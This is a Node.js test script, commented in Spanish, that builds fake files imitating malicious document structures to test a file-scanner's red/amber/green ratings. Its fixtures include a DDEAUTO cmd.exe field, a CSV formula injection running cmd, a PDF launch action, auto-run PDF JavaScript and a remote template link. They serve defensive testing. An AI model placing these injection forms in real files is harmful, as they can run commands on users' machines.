// Prueba el botón Revisar un archivo con archivos de mentira hechos aquí mismo.
// Ninguno es un virus de verdad, solo imitan cómo están hechos por dentro.
// Se ejecuta con: node tools/probar-archivos.js
const fs = require('fs');
const path = require('path');
const zlib = require('zlib');
const html = fs.readFileSync(path.join(__dirname, '..', 'index.html'), 'utf8');
const codigo = html.slice(html.indexOf('/*ARC*/'), html.indexOf('/*FINARC*/'));
const { arcMira, arcHuella } = new Function(codigo + ';return {arcMira,arcHuella}')();

const B = s => Buffer.from(s, 'latin1');
const u16 = n => { const b = Buffer.alloc(2); b.writeUInt16LE(n); return b; };
const u32 = n => { const b = Buffer.alloc(4); b.writeUInt32LE(n >>> 0); return b; };
// Hace un ZIP. Cada archivo es [nombre, contenido, comprimir, con contraseña]
function zip(archivos) {
  const loc = [], cen = []; let off = 0;
  for (const [n, d, comp, enc] of archivos) {
    const datos = Buffer.from(d), metido = comp ? zlib.deflateRawSync(datos) : datos, nombre = Buffer.from(n);
    const flag = enc ? 1 : 0, met = comp ? 8 : 0;
    const l = Buffer.concat([u32(0x04034b50), u16(20), u16(flag), u16(met), u32(0), u32(0), u32(metido.length), u32(datos.length), u16(nombre.length), u16(0), nombre, metido]);
    cen.push(Buffer.concat([u32(0x02014b50), u16(20), u16(20), u16(flag), u16(met), u32(0), u32(0), u32(metido.length), u32(datos.length), u16(nombre.length), u16(0), u16(0), u16(0), u16(0), u32(0), u32(off), nombre]));
    loc.push(l); off += l.length;
  }
  const c = Buffer.concat(cen);
  return Buffer.concat([...loc, c, u32(0x06054b50), u16(0), u16(0), u16(cen.length), u16(cen.length), u32(c.length), u32(off), u16(0)]);
}
const word = extra => zip([['[Content_Types].xml', '<x/>', true], ['word/document.xml', '<w/>', true], ...extra]);
const ole = nombre => Buffer.concat([Buffer.from('d0cf11e0a1b11ae1', 'hex'), Buffer.alloc(500), Buffer.from(nombre, 'utf16le'), Buffer.alloc(100)]);
const pdf = cuerpo => B('%PDF-1.7\n' + cuerpo + '\n%%EOF');

// [nombre, contenido, lo que tiene que salir: r rojo, a ámbar, g sin señales]
const casos = [
  ['factura.pdf', pdf('1 0 obj<</Type/Catalog>>endobj ' + '<</Type/Page>> '.repeat(4) + '<</A<</S/URI/URI(https://www.iberdrola.es/clientes)>>>>'), 'g'],
  ['citacion.pdf', pdf('<</Type/Catalog/OpenAction 2 0 R>> <</S/JavaScript/JS(app.alert(1))>>'), 'r'],
  ['escondido.pdf', pdf('<</Type/Catalog/#4Aava#53cript 2 0 R/AA<<>>>>'), 'r'],
  ['abrir.pdf', pdf('<</S/Launch/F(cmd.exe)>>'), 'r'],
  ['adjunto.pdf', pdf('<</Type/EmbeddedFile>> <</Type/Filespec/F(pago.exe)>>'), 'r'],
  ['aviso.pdf', pdf('<</Type/Page>> <</A<</S/URI/URI(https://justicia-citacion.top/ver)>>>> <</Encrypt 6 0 R>>'), 'a'],
  ['factura.zip', zip([['factura.pdf.exe', 'MZ' + '\0'.repeat(60)], ['leeme.txt', 'hola']]), 'r'],
  ['fotos.zip', zip([['fotos.rar', 'Rar!\x1a\x07\0']]), 'a'],
  ['con-clave.zip', zip([['documento.pdf', '%PDF-1.4 hola', false, true]]), 'a'],
  ['vacaciones.zip', zip([['playa.jpg', '\xff\xd8\xff\xe0hola'], ['mar.jpg', '\xff\xd8\xff\xe0hola']]), 'g'],
  ['informe.docx', word([['word/_rels/document.xml.rels', '<Relationship Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://x.com" TargetMode="External"/>', true]]), 'g'],
  ['macros.docx', word([['word/vbaProject.bin', '\0'.repeat(50)]]), 'r'],
  ['plantilla.docx', word([['word/_rels/settings.xml.rels', '<Relationship Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://malo.xyz/t.dotm" TargetMode="External"/>', true]]), 'r'],
  ['Factura.pdf', zip([['AndroidManifest.xml', '\0\x01'], ['classes.dex', 'dex\n035']]), 'r'],
  ['app.apk', zip([['AndroidManifest.xml', '\0\x01'], ['classes.dex', 'dex\n035']]), 'r'],
  ['foto.jpg', B('MZ\x90\0' + '\0'.repeat(200)), 'r'],
  ['playa.jpg', B('\xff\xd8\xff\xe0' + '\0'.repeat(200)), 'g'],
  ['acceso.pdf.lnk', Buffer.concat([u32(0x4c), Buffer.from('0114020000000000c000000000000046', 'hex'), Buffer.alloc(60)]), 'r'],
  ['factura‮fdp.exe', B('MZ' + '\0'.repeat(100)), 'r'],
  ['login.html', B('<!DOCTYPE html><html><form><input type="password"></form><script>eval(atob("YQ=="))</script></html>'), 'r'],
  ['dibujo.svg', B('<svg xmlns="http://www.w3.org/2000/svg"><script>location.href="x"</script></svg>'), 'r'],
  ['programa.js', B('var s=new ActiveXObject("WScript.Shell");'), 'r'],
  ['notas.txt', Buffer.from('Hola, recordatorio de la reunión del martes.\n'), 'g'],
  ['antiguo.doc', ole('_VBA_PROJECT'), 'r'],
  ['cifrado.xls', ole('EncryptedPackage'), 'a'],
  ['carta.rtf', B('{\\rtf1{\\object\\objemb{\\objdata 0105000002}}}'), 'r'],
  ['formulario.pdf', Buffer.concat([B('%PDF-1.7\n1 0 obj<</Type/ObjStm/N 1/First 4/Filter/FlateDecode/Length 99>>stream\n'), zlib.deflateSync(Buffer.from('2 0 <</Type/Catalog/OpenAction<</S/JavaScript/JS(app.launchURL("x"))>>>>')), B('\nendstream endobj\n%%EOF')]), 'r'],
  ['manual-rtf.rtf', B('{\\rtf1 Para incrustar se usa la palabra {\\b \\\\objdata} y {\\b \\\\object}.}'), 'g'],
  ['excel4.xlsm', zip([['[Content_Types].xml', '<x/>', true], ['xl/workbook.xml', '<w/>', true], ['xl/macrosheets/sheet1.xml', '<m/>', true]]), 'r'],
  ['sin-macros.xlsm', zip([['[Content_Types].xml', '<x/>', true], ['xl/workbook.xml', '<w/>', true]]), 'g'],
  ['dde.docx', zip([['[Content_Types].xml', '<x/>', true], ['word/document.xml', '<w:body><w:r><w:instrText> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc"</w:instrText></w:r></w:body>', true]]), 'r'],
  ['tabla.csv', B('nombre,importe\n=cmd|\' /C calc\'!A0,5\n'), 'r'],
  ['gastos.csv', B('fecha,concepto,importe\n01/12,luz,-45.20\n02/12,=SUMA(A1:A2),10\n'), 'g'],
  ['plano.tif', B('II*\0' + '\0'.repeat(100)), 'g'],
  ['disco.iso', Buffer.concat([Buffer.alloc(0x8001), B('CD001'), Buffer.alloc(100)]), 'a'],
];

(async () => {
  let mal = 0;
  for (const [n, b, esperado] of casos) {
    const r = await arcMira(n, new Uint8Array(b));
    const bien = r.v === esperado;
    if (!bien) mal++;
    console.log((bien ? 'bien ' : 'FALLA') + ' ' + r.v + ' ' + JSON.stringify(n) + ' → ' + r.T.n + (bien ? '' : '\n      ' + r.R.map(x => x.lvl + ' ' + x.t).join('\n      ')));
  }
  const h = await arcHuella(new TextEncoder().encode('abc'));
  if (h !== 'ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad') { mal++; console.log('FALLA la huella SHA-256'); }
  console.log(mal ? mal + ' pruebas fallan' : 'Todo bien, ' + (casos.length + 1) + ' pruebas');
  process.exitCode = mal ? 1 : 0;
})();
